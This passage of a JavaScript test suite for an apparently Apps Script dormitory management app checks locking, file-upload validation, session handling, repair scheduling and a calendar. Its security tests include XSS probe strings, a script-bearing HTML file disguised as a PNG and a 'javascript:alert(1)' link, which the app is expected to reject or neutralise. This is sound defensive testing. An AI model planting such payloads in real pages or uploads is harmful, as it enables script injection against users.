  check('งานพังกลางทาง ก็ยังคืนคิว', st.locks.held, 0);
  // จัดคอลัมน์ใหม่ (ล้างทั้งชีตแล้วเขียน) ต้องทำใต้ล็อก
  const fsh = getSpreadsheet_().getSheetByName(SHEETS.FINANCE);
  const before = JSON.stringify(readRows_(SHEETS.FINANCE).map(r => [r.id, r.date, r.amount]));
  // สลับคอลัมน์ 1 กับ 2 ทั้งหัวตารางและข้อมูล (เหมือนมีคนลากคอลัมน์ในชีต)
  const n = fsh.getLastRow();
  const colA = fsh.getRange(1, 1, n, 1).getValues(), colB = fsh.getRange(1, 2, n, 1).getValues();
  fsh.getRange(1, 1, n, 1).setValues(colB); fsh.getRange(1, 2, n, 1).setValues(colA);
  const t1 = st.locks.taken;
  check('จัดคอลัมน์ใหม่แล้วข้อมูลกลับมาตรงเดิมทุกแถว',
    JSON.stringify(readRows_(SHEETS.FINANCE).map(r => [r.id, r.date, r.amount])), before);
  check('จัดคอลัมน์ใหม่ทำใต้ล็อก', st.locks.taken > t1, true);
  check('จัดคอลัมน์เสร็จคืนคิว', st.locks.held, 0);

  // ── ไฟล์แนบ: รับเฉพาะรูป/PDF ดูจากเนื้อไฟล์จริง
  const b64 = buf => 'data:application/octet-stream;base64,' + Buffer.from(buf).toString('base64');
  const jpg = b64([0xff, 0xd8, 0xff, 0xe0, 0, 0x10, 0x4a, 0x46]);
  const html = b64(Buffer.from('<html><script>alert(1)</script></html>'));
  const ok1 = api('file.upload', { _key: admKey, bucket: 'misc', files: [{ name: 'slip.jpg', mimeType: '', dataUrl: jpg }] });
  check('อัปโหลดรูป JPG ได้ (แม้หน้าเว็บไม่บอกชนิดไฟล์)', ok1.ok && ok1.data.length === 1, true);
  const bad = api('file.upload', { _key: admKey, bucket: 'misc', files: [{ name: 'x.png', mimeType: 'image/png', dataUrl: html }] });
  check('ไฟล์ HTML ที่ปลอมชื่อเป็น .png ถูกปฏิเสธ', bad.ok, false);
  check('บอกชนิดไฟล์ที่รับ', /เฉพาะรูปภาพ/.test(bad.error || ''), true);
  const pdf = b64(Buffer.from('%PDF-1.7\n'));
  check('อัปโหลด PDF ได้', api('file.upload', { _key: admKey, bucket: 'misc', files: [{ name: 'r.pdf', dataUrl: pdf }] }).ok, true);
  const mixed = api('file.upload', { _key: admKey, bucket: 'misc', files: [{ name: 'a.jpg', dataUrl: jpg }, { name: 'b.exe', dataUrl: html }] });
  check('มีไฟล์ไม่ผ่านปนมา: ไม่สร้างไฟล์ไหนเลย', mixed.ok, false);

  // ── ลบ/อ่านไฟล์ได้เฉพาะไฟล์ในโฟลเดอร์ของระบบ
  const mine = ok1.data[0].id;
  const outside = DriveApp.createFolder('เอกสารส่วนตัวของเจ้าของ').createFile({ n: 'สัญญา.pdf' }).getId();
  check('ลบไฟล์นอกโฟลเดอร์ของระบบไม่ได้', api('file.trash', { _key: admKey, id: outside }).ok, false);
  let ocrOut = ''; try { appFileById_(outside); } catch (e) { ocrOut = e.message; }
  check('อ่านข้อความ (OCR) จากไฟล์นอกโฟลเดอร์ของระบบไม่ได้', /ไม่ได้อยู่ในโฟลเดอร์/.test(ocrOut), true);
  check('ไฟล์ที่ระบบอัปโหลดเอง เปิดได้', !!appFileById_(mine), true);
  check('ลบไฟล์แนบของระบบได้ตามปกติ', api('file.trash', { _key: admKey, id: mine }).ok, true);
  // ลิงก์แปลก ๆ ในช่องไฟล์แนบ ไม่กลายเป็นลิงก์
  check('javascript: ในช่องไฟล์แนบ ไม่ถูกส่งเป็นลิงก์', toFileRefs_('javascript:alert(1)')[0].url, '');
  check('ลิงก์ https ทั่วไปยังใช้ได้', toFileRefs_('https://example.com/a.pdf')[0].url, 'https://example.com/a.pdf');

  // ── ย้ายข้อมูล: ทำสำเนาทั้งไฟล์ก่อน และคืนคิว
  st.copies = [];
  props_().setProperty('SCHEMA_VERSION', '9');
  runMigrations_();
  check('ย้ายข้อมูลแล้วทำสำเนาทั้งไฟล์ไว้ก่อน', st.copies.length, 1);
  check('ย้ายข้อมูลเสร็จคืนคิว', st.locks.held, 0);
  st.copies = [];
  runMigrations_();
  check('ไม่มีอะไรต้องย้าย ไม่ทำสำเนาซ้ำ', st.copies.length, 0);
  saveDebt_(Object.assign({}, readRows_(SHEETS.DEBTS).find(d => d.title.indexOf('ค่าก่อสร้าง') >= 0), { alsoIn: '' }));
}

console.log('\n── 32. การแจ้งเตือน: เห็นแล้วตัวเลขหาย รายการยังอยู่จนกว่าจะแก้ ──');
{
  const st = require('./mock-gas.js').store;
  const admKey = getSetting_('admin_token', '');
  saveUser_({ username: 'notiftest', name: 'ทดสอบแจ้งเตือน', role: 'แก้ไขได้', password: 'TestPass#2026' }, 'ผู้ดูแล');
  saveUser_({ username: 'notiftwo', name: 'อีกคน', role: 'แก้ไขได้', password: 'TestPass#2026' }, 'ผู้ดูแล');
  const ses = api('auth.login', { username: 'notiftest', password: 'TestPass#2026' }).data.session;
  const ses2 = api('auth.login', { username: 'notiftwo', password: 'TestPass#2026' }).data.session;
  const A = (s) => api('app.alerts', { _session: s || ses }).data;
  const seeAll = (s, a) => api('app.alertsSeen', { _session: s || ses, keys: a.index.map(x => x.key), live: a.index.map(x => x.key) });

  const a0 = A();
  check('บัญชีผู้ใช้จำ "เห็นแล้ว" ไว้ที่บัญชี', a0.seenStore, 'account');
  check('ยังไม่เคยเปิดดู: ทุกเรื่องนับเป็นเรื่องใหม่', a0.unseen, a0.total);
  check('ส่งดัชนีครบทุกเรื่อง (แม้รายละเอียดถูกจำกัด)', a0.index.length, a0.total);

  // เปิดกระดิ่ง ต้องไม่ไปเขียนชีต (ไม่งั้นทุกเครื่องคิดว่ามีคนแก้ข้อมูลแล้วโหลดใหม่หมด) และไม่เข้าคิวเขียน
  const ver0 = dataVersion_(), taken0 = st.locks.taken;
  const r = seeAll(ses, a0);
  check('จดว่าเห็นแล้วได้', r.ok && r.data.stored, true);
  check('เปิดกระดิ่งไม่ทำให้ไฟล์ชีตเปลี่ยน (เครื่องอื่นไม่ต้องโหลดใหม่)', dataVersion_(), ver0);
  check('เปิดกระดิ่งไม่เข้าคิวเขียน (ไม่ถ่วงการบันทึกของคนอื่น)', st.locks.taken, taken0);

  const a1 = A();
  check('เปิดดูแล้ว: ตัวเลขเรื่องใหม่เป็น 0', a1.unseen, 0);
  check('เปิดดูแล้ว: รายการยังอยู่ครบ', a1.total, a0.total);
  check('เปิดดูแล้ว: ตัวเลขงานค้างบนเมนูไม่เปลี่ยน', JSON.stringify(a1.counts), JSON.stringify(a0.counts));
  check('แต่ละคนเห็นแยกกัน: อีกบัญชียังเป็นเรื่องใหม่ทั้งหมด', A(ses2).unseen, a0.total);

  // มีงานซ่อมใหม่เข้ามา → ตัวเลขกลับมา 1 (เฉพาะเรื่องใหม่)
  const job = api('repair.save', { _key: admKey, record: { room: '212', items: 'ก๊อกรั่ว', status: 'รอดำเนินการ', reportDate: todayIso_() } }).data;
  const a2 = A();
  check('มีเรื่องใหม่: ตัวเลขขึ้นมาเฉพาะเรื่องใหม่', a2.unseen, 1);
  check('เรื่องใหม่อยู่หน้างานซ่อม', a2.unseenByModule.repairs, 1);

  // เรื่องเดิมที่หนักขึ้นต้องเด้งเตือนอีกครั้ง
  seeAll(ses, a2);
  check('เห็นเรื่องใหม่แล้ว ตัวเลขหาย', A().unseen, 0);
  api('repair.save', { _key: admKey, record: Object.assign(findRow_(SHEETS.ROOM_REPAIRS, job.id), { reportDate: '2026-01-02' }) });
  const lateItem = A().items.find(x => x.ref === job.id);
  check('งานเดิมเพิ่งเลยกำหนด: เด้งเตือนอีกครั้ง', !!lateItem && !lateItem.seen, true);
  seeAll(ses, A());
  // ด่วน+ยังไม่เลยกำหนด กับ ไม่ด่วน+เลยกำหนด สีป้ายเดียวกัน แต่เป็นคนละสถานะ ต้องแยกได้
  check('รหัสแยกสถานะจริง ไม่ใช่สีป้าย (เลยกำหนด = ระดับ 2)', /#2$/.test(lateItem.key), true);
  api('repair.save', { _key: admKey, record: Object.assign(findRow_(SHEETS.ROOM_REPAIRS, job.id), { priority: 'ด่วนมาก' }) });
  const urg = A().items.find(x => x.ref === job.id);
  check('งานเดิมกลายเป็นด่วนมาก: เด้งเตือนอีกครั้ง', !!urg && !urg.seen && urg.level === 'danger', true);

  // เรื่องเบาลง (นัดใหม่ล่วงหน้า ไม่เลยกำหนดแล้ว) ต้องไม่เด้งว่าเป็นเรื่องใหม่
  seeAll(ses, A());
  const future = new Date(Date.now() + 5 * 86400000).toISOString().slice(0, 10);
  api('repair.save', { _key: admKey, record: Object.assign(findRow_(SHEETS.ROOM_REPAIRS, job.id),
    { reportDate: todayIso_(), bookDate: future }) });
  const calm = A().items.find(x => x.ref === job.id);
  check('เรื่องเบาลง (นัดใหม่): ไม่เด้งว่าเป็นเรื่องใหม่', !!calm && calm.seen, true);
  check('แต่ถ้ากลับมาหนักอีกก็ยังเตือน', (() => {
    api('repair.save', { _key: admKey, record: Object.assign(findRow_(SHEETS.ROOM_REPAIRS, job.id), { reportDate: '2026-01-02', bookDate: '' }) });
    const back = A().items.find(x => x.ref === job.id);
    return !!back && back.seen;   // เคยเห็นระดับด่วนมาก+เลยกำหนดไปแล้ว ระดับนี้ไม่ต้องเตือนซ้ำ
  })(), true);

  // คำขอจดเห็นแล้วสองอันซ้อนกัน (เปิดกระดิ่ง + ข้อมูลรอบใหม่) ต้องไม่ทับกันจนบางเรื่องหาย
  seeAll(ses, A());
  const live = A().index.map(x => x.key);
  api('app.alertsSeen', { _session: ses, keys: live.slice(0, 1), live: live });   // คำขอที่มีแค่บางเรื่อง
  check('คำขอที่มีแค่บางเรื่อง ไม่ลบเรื่องอื่นที่เห็นไปแล้ว', A().unseen, 0);

  // บิลรายเดือน: บันทึกไปบางส่วน (เรื่องเล็กลง) ไม่นับเป็นเรื่องใหม่
  seeAll(ses, A());
  const bill = A().items.find(x => x.module === 'finance');
  if (bill) {
    const now = new Date();
    const f = saveFinance_({ date: todayIso_(), kind: 'ค่าไฟฟ้า', amount: 100 });
    const bill2 = A().items.find(x => x.module === 'finance');
    check('บันทึกบิลไปบางส่วน: ไม่เด้งว่าเป็นเรื่องใหม่', !bill2 || bill2.seen, true);
    deleteFinance_(f.id);
  }

  // แก้ที่ต้นเหตุแล้ว → หายจากกล่อง และจำ "เห็นแล้ว" ของเรื่องที่จบไปแล้วถูกตัดทิ้ง
  api('repair.save', { _key: admKey, record: Object.assign(findRow_(SHEETS.ROOM_REPAIRS, job.id), { status: 'เสร็จสิ้น' }) });
  const a4 = A();
  check('ปิดงานแล้วหายจากกล่อง', a4.items.some(x => x.ref === job.id), false);
  check('ปิดงานแล้วตัวเลขงานค้างลดลง', a4.counts.repairs, a0.counts.repairs);
  seeAll(ses, a4);
  const stored = JSON.parse(props_().getProperty('alertSeen:notiftest') || '[]');
  check('จำเฉพาะเรื่องที่ยังค้าง ไม่บวมขึ้นเรื่อย ๆ', stored.every(k => a4.index.some(x => x.key === k)), true);
  const huge = Array.from({ length: 3000 }, (_, n) => 'repairs:FAKE' + n + ':open');
  api('app.alertsSeen', { _session: ses, keys: huge, live: huge });
  check('จำได้ไม่เกินขนาดที่เก็บได้', (props_().getProperty('alertSeen:notiftest') || '').length <= 8000, true);

  // กล่องกับแดชบอร์ดใช้รายการเดียวกัน
  const dashRepairs = dashboard_(String(new Date().getFullYear())).alerts.filter(x => x.module === 'repairs').length;
  check('แดชบอร์ดกับกล่องแจ้งเตือนนับงานซ่อมตรงกัน', dashRepairs, a4.counts.repairs);

  // คนดูอย่างเดียวก็จดเห็นแล้วได้ (ไม่ใช่การแก้ข้อมูลหอ)
  saveUser_({ username: 'viewonly', name: 'ดูอย่างเดียว', role: 'ดูอย่างเดียว', password: 'ViewPass#2026' }, 'ผู้ดูแล');
  const vs = api('auth.login', { username: 'viewonly', password: 'ViewPass#2026' }).data.session;
  check('คนดูอย่างเดียวจดว่าเห็นแล้วได้', api('app.alertsSeen', { _session: vs, keys: [], live: [] }).ok, true);
  check('เข้าด้วยกุญแจ (ไม่มีบัญชี) ให้หน้าเว็บจำเอง', api('app.alerts', { _key: admKey }).data.seenStore, 'device');
  check('ยังไม่ล็อกอิน จดเห็นแล้วไม่ได้',
    (() => { const o = global.Session.getActiveUser; global.Session.getActiveUser = () => ({ getEmail: () => '' });
      const ok = api('app.alertsSeen', { keys: [] }).ok; global.Session.getActiveUser = o; return ok; })(), false);
  api('repair.delete', { _key: admKey, id: job.id });
  ['notiftest', 'notiftwo', 'viewonly'].forEach(u => deleteUser_(u, 'ผู้ดูแล', ''));
}

console.log('\n── 33. ตรวจเชิงลึก: การตั้งค่าและรหัสผ่าน ──');
{
  const admKey = getSetting_('admin_token', '');
  const save = v => api('settings.save', { _key: admKey, values: v });
  check('ใส่รหัสผิดได้ -1 ครั้ง ถูกปฏิเสธ', save({ login_max_fail: '-1' }).ok, false);
  check('อยู่ในระบบได้ 100000 ชั่วโมง ถูกปฏิเสธ', save({ session_hours: '100000' }).ok, false);
  check('สำรองตอน 25 นาฬิกา ถูกปฏิเสธ', save({ backup_hour: '25' }).ok, false);
  check('บอกช่วงที่ใช้ได้', /ต้องอยู่ระหว่าง 3–20/.test(save({ login_max_fail: '0' }).error || ''), true);
  check('ค่าในช่วงปกติยังบันทึกได้', save({ login_max_fail: '6' }).ok, true);
  save({ login_max_fail: '5' });
  // ค่าเก่าที่บันทึกไว้ก่อนมีกติกา (นอกช่วง) ต้องไม่ทำให้แก้ช่องอื่นไม่ได้ (หน้าเว็บส่งทุกช่องมาพร้อมกัน)
  setSetting_('late_fee', '200000');
  const all = {}; listSettings_('ผู้ดูแล').groups.forEach(g => g.items.forEach(it => { if (!it.readOnly) all[it.key] = it.value; }));
  all.building_name = 'The M Corner AP';
  check('ค่าเก่านอกช่วง ไม่ขวางการบันทึกช่องอื่น', save(all).ok, true);
  setSetting_('late_fee', '0');
  check('ส่งช่วงที่ใช้ได้ไปให้หน้าเว็บ', listSettings_('ผู้ดูแล').groups.some(g => g.items.some(it => it.key === 'session_hours' && it.max === 720)), true);

  // เปลี่ยนรหัสผ่าน → เครื่องอื่นหลุด เครื่องที่ใช้อยู่ยังอยู่
  saveUser_({ username: 'pwtest', name: 'ทดสอบรหัส', role: 'แก้ไขได้', password: 'OldPass#2026' }, 'ผู้ดูแล');
  const phone = api('auth.login', { username: 'pwtest', password: 'OldPass#2026' }).data.session;
  const pc = api('auth.login', { username: 'pwtest', password: 'OldPass#2026' }).data.session;
  const pcPin = api('auth.setPin', { _session: pc, pin: '482915', device: 'คอมที่บ้าน' }).data;
  const phonePin = api('auth.setPin', { _session: phone, pin: '739164', device: 'มือถือ' }).data;
  const r = api('auth.changePassword', { _session: pc, _device: pcPin.device, oldPassword: 'OldPass#2026', newPassword: 'NewPass#2026' });
  check('เปลี่ยนรหัสผ่านได้', r.ok, true);
  // ตรวจที่ตัวการเข้าใช้งานโดยตรง (ในตัวจำลอง คำขอที่ไม่มีการเข้าใช้งานจะได้สิทธิ์เจ้าของชีตแทน)
  check('เครื่องที่กดเปลี่ยนยังใช้งานต่อได้', !!findSession_(pc), true);
  check('เครื่องอื่นถูกออกจากระบบ', findSession_(phone), null);
  check('เครื่องอื่นไม่ถูกนับเป็นผู้ใช้คนนี้แล้ว', sessionUser_(phone), null);
  check('PIN ของเครื่องที่กดเปลี่ยนยังใช้ได้', !!findSession_(pcPin.device), true);
  check('PIN ของเครื่องอื่นถูกยกเลิก', findSession_(phonePin.device), null);
  check('รหัสใหม่ใช้ล็อกอินได้', api('auth.login', { username: 'pwtest', password: 'NewPass#2026' }).ok, true);
  deleteUser_('pwtest', 'ผู้ดูแล', '');
}

console.log('\n── 34. นัดข้ามปี: งานที่ยังไม่เสร็จต้องเห็นเสมอ และกรอกซ้ำไม่ได้ ──');
{
  const admKey = getSetting_('admin_token', '');
  const Y = new Date().getFullYear(), now = String(Y), next = (Y + 1) + '-01-01';
  const room = m => m.rooms.find(r => r.room === '211');
  const before = repairMatrix_(now);
  const b211 = room(before);

  // เหตุการณ์จริง: ดูปีนี้อยู่ แจ้งซ่อมห้อง 211 นัด 1 ม.ค. ปีหน้า
  const rec = { room: '211', bookDate: next, items: '211 ย้ายออก | ทำความสะอาด', cost: 1000 };
  const r1 = api('repair.save', { _key: admKey, record: Object.assign({}, rec) });
  check('บันทึกงานที่นัดปีหน้าได้', r1.ok, true);
  check('งานถูกจัดเป็นของปีหน้า (หน้าเว็บใช้ค่านี้บอกผู้ใช้)', r1.data.year, Y + 1);

  const m1 = repairMatrix_(now);
  check('ผังห้องปีนี้: ห้อง 211 ขึ้นว่ามีงานค้าง', room(m1).openCount, b211.openCount + 1);
  const shownRec = room(m1).records.find(x => x.id === r1.data.id);
  check('งานอยู่ในรายการของห้อง พร้อมป้ายบอกปี', !!shownRec && shownRec.otherYear, String(Y + 1));
  check('ตารางรายการปีนี้เห็นงานนี้', listRoomRepairs_(now, 'all', 'all').some(x => x.id === r1.data.id), true);
  check('ค่าใช้จ่ายของปีนี้ไม่รวมงานของปีหน้า', m1.totalCost, before.totalCost);
  check('ค่าใช้จ่ายของห้องในปีนี้ไม่รวมงานของปีหน้า', room(m1).cost, b211.cost);
  check('จำนวนงานของปีนี้ไม่นับงานของปีหน้า', m1.totalJobs, before.totalJobs);
  check('ดูปีก่อน ๆ ไม่มีงานนี้ปน', listRoomRepairs_(String(Y - 1), 'all', 'all').some(x => x.id === r1.data.id), false);
  check('ดูปีหน้า เห็นงานนี้ตามปกติ ไม่มีป้ายปีอื่น',
    (listRoomRepairs_(String(Y + 1), 'all', 'all').find(x => x.id === r1.data.id) || {}).otherYear, undefined);
  check('งานค้างในผังห้อง = จำนวนงานซ่อมในกระดิ่ง', m1.openJobs, api('app.alerts', { _key: admKey }).data.counts.repairs);

  // กรอกซ้ำอีกสองครั้งแบบที่เกิดขึ้นจริง
  const r2 = api('repair.save', { _key: admKey, record: Object.assign({}, rec) });
  check('กรอกซ้ำถูกปฏิเสธ', r2.ok, false);
  check('บอกเหตุผลว่ามีงานนี้อยู่แล้ว', /มีงานนี้อยู่แล้ว/.test(r2.error || ''), true);
  check('ไม่มีรายการซ้ำเพิ่มในชีต', readRows_(SHEETS.ROOM_REPAIRS).filter(x => x.room === '211' && x.bookDate === next).length, 1);
  check('งานต่างกัน (รายการอื่น) ยังบันทึกได้',
    (() => { const o = api('repair.save', { _key: admKey, record: { room: '211', bookDate: next, items: 'เปลี่ยนหลอดไฟ' } });
      if (o.ok) api('repair.delete', { _key: admKey, id: o.data.id }); return o.ok; })(), true);
  check('แก้ไขงานเดิมไม่โดนกันว่าซ้ำ',
    api('repair.save', { _key: admKey, record: Object.assign({}, findRow_(SHEETS.ROOM_REPAIRS, r1.data.id), { note: 'โทรยืนยันแล้ว' }) }).ok, true);

  // ทำเสร็จแล้ว = เป็นงานของปีที่ทำจริง ไม่ค้างในปีนี้อีก
  api('repair.save', { _key: admKey, record: Object.assign({}, findRow_(SHEETS.ROOM_REPAIRS, r1.data.id), { status: 'เสร็จสิ้น', repairDate: next }) });
  check('ปิดงานแล้วไม่ค้างในผังปีนี้', room(repairMatrix_(now)).openCount, b211.openCount);
  check('ปิดแล้วกรอกงานแบบเดียวกันรอบใหม่ได้ (ไม่ใช่งานซ้ำ)',
    (() => { const o = api('repair.save', { _key: admKey, record: Object.assign({}, rec) });
      if (o.ok) api('repair.delete', { _key: admKey, id: o.data.id }); return o.ok; })(), true);
  api('repair.delete', { _key: admKey, id: r1.data.id });

  // งานค้างจากปีก่อนก็ต้องเห็นในปีนี้
  const old = api('repair.save', { _key: admKey, record: { room: '212', reportDate: (Y - 1) + '-12-20', items: 'ประตูฝืด' } });
  check('งานค้างจากปีก่อนเห็นในปีนี้', listRoomRepairs_(now, 'all', 'all').some(x => x.id === old.data.id), true);
  api('repair.delete', { _key: admKey, id: old.data.id });

  // ล้างแอร์: นัดปีหน้า
  const ac0 = acMatrix_(now).rooms.find(r => r.room === '211').bookedInYear;
  const acDone0 = acMatrix_(now).doneInYear;
  const a1 = api('ac.save', { _key: admKey, record: { room: '211', bookDate: next } });
  check('ล้างแอร์: นัดปีหน้าเห็นในผังปีนี้', acMatrix_(now).rooms.find(r => r.room === '211').bookedInYear, ac0 + 1);
  check('ล้างแอร์: อยู่ในตารางปีนี้พร้อมป้ายปี', (listAcService_(now, 'all').find(x => x.id === a1.data.id) || {}).otherYear, String(Y + 1));
  check('ล้างแอร์: นัดซ้ำห้องเดิมวันเดิมถูกปฏิเสธ', api('ac.save', { _key: admKey, record: { room: '211', bookDate: next } }).ok, false);
  check('ล้างแอร์: ยอดล้างแล้วของปีนี้ไม่เปลี่ยน', acMatrix_(now).doneInYear, acDone0);
  api('ac.delete', { _key: admKey, id: a1.data.id });

  // งานตึก: นัดปีหน้า
  const b1 = api('building.save', { _key: admKey, record: { title: 'ทาสีรั้ว', zone: 'อื่น ๆ', bookDate: next } });
  check('งานตึก: นัดปีหน้าเห็นในตารางปีนี้', (listBuildingRepairs_(now, 'all', 'all').find(x => x.id === b1.data.id) || {}).otherYear, String(Y + 1));
  check('งานตึก: กรอกซ้ำถูกปฏิเสธ', api('building.save', { _key: admKey, record: { title: 'ทาสีรั้ว', zone: 'อื่น ๆ', bookDate: next } }).ok, false);
  api('building.delete', { _key: admKey, id: b1.data.id });
}

console.log('\n── 35. รอบตรวจ bug: นัดหลายห้อง และสำเนาก่อนย้ายข้อมูล ──');
{
  const st = require('./mock-gas.js').store;
  const admKey = getSetting_('admin_token', '');
  const day = (new Date().getFullYear() + 1) + '-02-10';
  const n0 = readRows_(SHEETS.AC_SERVICE).length;
  const r1 = api('ac.bulkBook', { _key: admKey, rooms: ['311', '312', '311'], bookDate: day });
  check('นัดหลายห้อง: ห้องที่ติ๊กซ้ำนับครั้งเดียว', r1.data, 2);
  const r2 = api('ac.bulkBook', { _key: admKey, rooms: ['311', '312', '314'], bookDate: day });
  check('กดสร้างนัดซ้ำ: เพิ่มเฉพาะห้องที่ยังไม่มีนัด', r2.data, 1);
  check('ไม่มีนัดซ้อน', readRows_(SHEETS.AC_SERVICE).length, n0 + 3);
  check('ทุกห้องมีนัดแล้ว: บอกชัด ไม่สร้างอะไร', api('ac.bulkBook', { _key: admKey, rooms: ['311', '312'], bookDate: day }).ok, false);
  check('วันที่นัดที่ไม่มีจริงถูกปฏิเสธ', api('ac.bulkBook', { _key: admKey, rooms: ['315'], bookDate: '2027-02-30' }).ok, false);
  readRows_(SHEETS.AC_SERVICE).filter(r => r.bookDate === day).forEach(r => deleteAcService_(r.id));
  check('ล้างข้อมูลทดสอบแล้ว', readRows_(SHEETS.AC_SERVICE).length, n0);

  // สำเนาก่อนย้ายข้อมูล: คัดลอกทีละแผ่น (ไม่พาโค้ด Apps Script ไปด้วย) และไม่มีแผ่น Sessions
  st.copies = []; st.copyDetail = [];
  props_().setProperty('SCHEMA_VERSION', '9');
  runMigrations_();
  const snap = st.copyDetail[0];
  const names = snap ? snap.sheets.map(x => x.getName()) : [];
  check('ทำสำเนาเป็นไฟล์ชีตใหม่ 1 ไฟล์', st.copies.length, 1);
  check('สำเนามีแผ่นข้อมูลหลักครบ', [SHEETS.DEBTS, SHEETS.DEBT_PAYMENTS, SHEETS.ROOM_REPAIRS, SHEETS.FINANCE].every(n => names.indexOf(n) >= 0), true);
  check('แผ่นในสำเนาใช้ชื่อเดิม (ไม่มีคำว่า Copy of)', names.some(n => /^Copy of/.test(n)), false);
  check('สำเนาไม่มีแผ่น Sessions (รหัสการเข้าใช้งาน)', names.indexOf(SHEETS.SESSIONS), -1);
  check('แผ่นเปล่าที่ติดมากับไฟล์ใหม่ถูกลบ', names.indexOf('Sheet1'), -1);
  saveDebt_(Object.assign({}, readRows_(SHEETS.DEBTS).find(d => d.title.indexOf('ค่าก่อสร้าง') >= 0), { alsoIn: '' }));
}

console.log('\n── 36. ปฏิทินงานรวม ──');
{
  const admKey = getSetting_('admin_token', '');
  const today = todayIso_(), Y = new Date().getFullYear();
  const thisYm = today.slice(0, 7), nextJan = (Y + 1) + '-01';
  const cal = ym => api('calendar.month', { _key: admKey, ym: ym }).data;
  const has = (c, mod, re, state) => c.events.some(e => e.module === mod && re.test(e.title) && (!state || e.state === state));

  const c0 = cal(thisYm);
  check('เรียกปฏิทินเดือนนี้ได้', c0.ym, thisYm);
  check('บอกจำนวนวันของเดือนถูก', c0.days, new Date(Y, Number(thisYm.slice(5)), 0).getDate());
  check('ทุกเหตุการณ์อยู่ในเดือนที่ขอ', c0.events.every(e => e.date.slice(0, 7) === thisYm), true);
  check('ทุกเหตุการณ์มีสถานะที่รู้จัก', c0.events.every(e => ['done', 'due', 'late'].indexOf(e.state) >= 0), true);
  check('เรียงตามวันที่', c0.events.every((e, i, a) => i === 0 || a[i - 1].date <= e.date), true);
  check('เดือนที่ส่งมามั่ว ๆ ใช้เดือนนี้แทน', cal('2026-13').ym, thisYm);
  check('ไม่ส่งเดือน ใช้เดือนนี้', cal('').ym, thisYm);

  // งานที่นัดปีหน้า เห็นในปฏิทินเดือน ม.ค. ปีหน้า โดยไม่ต้องสลับปี
  const fix = api('repair.save', { _key: admKey, record: { room: '211', bookDate: nextJan + '-01', items: '211 ย้ายออก | ทำความสะอาด' } }).data;
  const acb = api('ac.save', { _key: admKey, record: { room: '212', bookDate: nextJan + '-05' } }).data;
  const bld = api('building.save', { _key: admKey, record: { title: 'ล้างถังเก็บน้ำ', zone: 'อื่น ๆ', bookDate: nextJan + '-10' } }).data;
  const cj = cal(nextJan);
  check('นัดซ่อมปีหน้าขึ้นในปฏิทิน', has(cj, 'repairs', /นัดซ่อม ห้อง 211/, 'due'), true);
  check('รายละเอียดงานซ่อมอ่านง่าย (ไม่มี [ ] ติดมา)', (cj.events.find(e => e.ref === fix.id) || {}).detail, '211 ย้ายออก');
  check('นัดล้างแอร์ปีหน้าขึ้นในปฏิทิน', has(cj, 'ac', /นัดล้างแอร์ ห้อง 212/, 'due'), true);
  check('นัดงานตึกปีหน้าขึ้นในปฏิทิน', has(cj, 'building', /ล้างถังเก็บน้ำ/, 'due'), true);
  check('งานของเดือนอื่นไม่ปนมาเดือนนี้', c0.events.some(e => e.ref === fix.id), false);

  // ทำเสร็จแล้ว ย้ายไปอยู่วันที่ทำจริง และขึ้นว่าเสร็จ
  api('repair.save', { _key: admKey, record: Object.assign({}, findRow_(SHEETS.ROOM_REPAIRS, fix.id), { status: 'เสร็จสิ้น', repairDate: nextJan + '-03' }) });
  const done = cal(nextJan).events.find(e => e.ref === fix.id);
  check('ซ่อมเสร็จ: ย้ายไปวันที่ซ่อมจริง และขึ้นว่าเสร็จ', done && done.date + ' ' + done.state, nextJan + '-03 done');
  // ยกเลิกแล้วไม่ขึ้น
  api('ac.setStatus', { _key: admKey, id: acb.id, status: 'ยกเลิก' });
  check('นัดที่ยกเลิกแล้วไม่ขึ้นในปฏิทิน', cal(nextJan).events.some(e => e.ref === acb.id), false);

  // นัดที่เลยวันแล้วยังไม่ได้ทำ = เลยกำหนด
  const lateJob = api('repair.save', { _key: admKey, record: { room: '214', bookDate: thisYm + '-01', items: 'เลยนัดแล้ว' } }).data;
  if (today > thisYm + '-01') check('นัดที่เลยวันแล้วยังไม่ทำ ขึ้นว่าเลยกำหนด', cal(thisYm).events.find(e => e.ref === lateJob.id).state, 'late');

  // หนี้: วันครบกำหนดผ่อนของก้อนที่ยังไม่ปิด ขึ้นทุกเดือนตั้งแต่เดือนนี้ · ก้อนที่จ่ายครบไม่ขึ้น
  check('วันครบกำหนดผ่อนค่าก่อสร้างขึ้นในเดือนหน้า ๆ', has(cj, 'debt', /ครบกำหนดผ่อน: ค่าก่อสร้าง/), true);
  check('ก้อนที่จ่ายครบแล้ว (ที่ดิน) ไม่ขึ้นให้ผ่อนอีก', has(cj, 'debt', /ครบกำหนดผ่อน: ซื้อที่ดิน/), false);
  check('เดือนที่ผ่านไปแล้วไม่สร้างกำหนดผ่อนย้อนหลัง', has(cal((Y - 1) + '-03'), 'debt', /ครบกำหนดผ่อน/), false);
  const due = cal(thisYm).events.find(e => /ครบกำหนดผ่อน: ค่าก่อสร้าง/.test(e.title));
  check('วันครบกำหนดตรงกับวันที่ตั้งไว้ในก้อนหนี้ (วันที่ 20)', due && due.date, thisYm + '-20');
  const build = readRows_(SHEETS.DEBTS).find(d => d.title.indexOf('ค่าก่อสร้าง') >= 0);
  const pay = saveDebtPayment_({ ledger: 'หนี้หลัก', debtId: build.id, payDate: thisYm + '-15', principal: 80000 });
  const c1 = cal(thisYm);
  check('โอนของเดือนนี้แล้ว: วันครบกำหนดขึ้นว่าเรียบร้อย', c1.events.find(e => /ครบกำหนดผ่อน: ค่าก่อสร้าง/.test(e.title)).state, 'done');
  check('รายการที่โอนจริงขึ้นในวันที่โอน', c1.events.some(e => e.ref === pay.id && e.date === thisYm + '-15' && e.state === 'done'), true);
  deleteDebtPayment_(pay.id);
  // เดือนที่มี 28–30 วัน กำหนดวันที่ 31 ต้องไม่หลุดเดือน
  const d31 = saveDebt_({ ledger: 'หนี้รอง', title: 'ทดสอบสิ้นเดือน', principal: 1000, dueDay: 31, status: 'กำลังผ่อน' });
  const feb = cal((Y + 1) + '-02');
  check('กำหนดวันที่ 31 ในเดือน ก.พ. เลื่อนมาวันสุดท้ายของเดือน',
    (feb.events.find(e => /ทดสอบสิ้นเดือน/.test(e.title)) || {}).date, (Y + 1) + '-02-' + feb.days);
  deleteDebt_(d31.id);

  // สิทธิ์: คนดูอย่างเดียวดูได้ ยังไม่ล็อกอินดูไม่ได้
  setSetting_('share_link_enabled', 'เปิด');
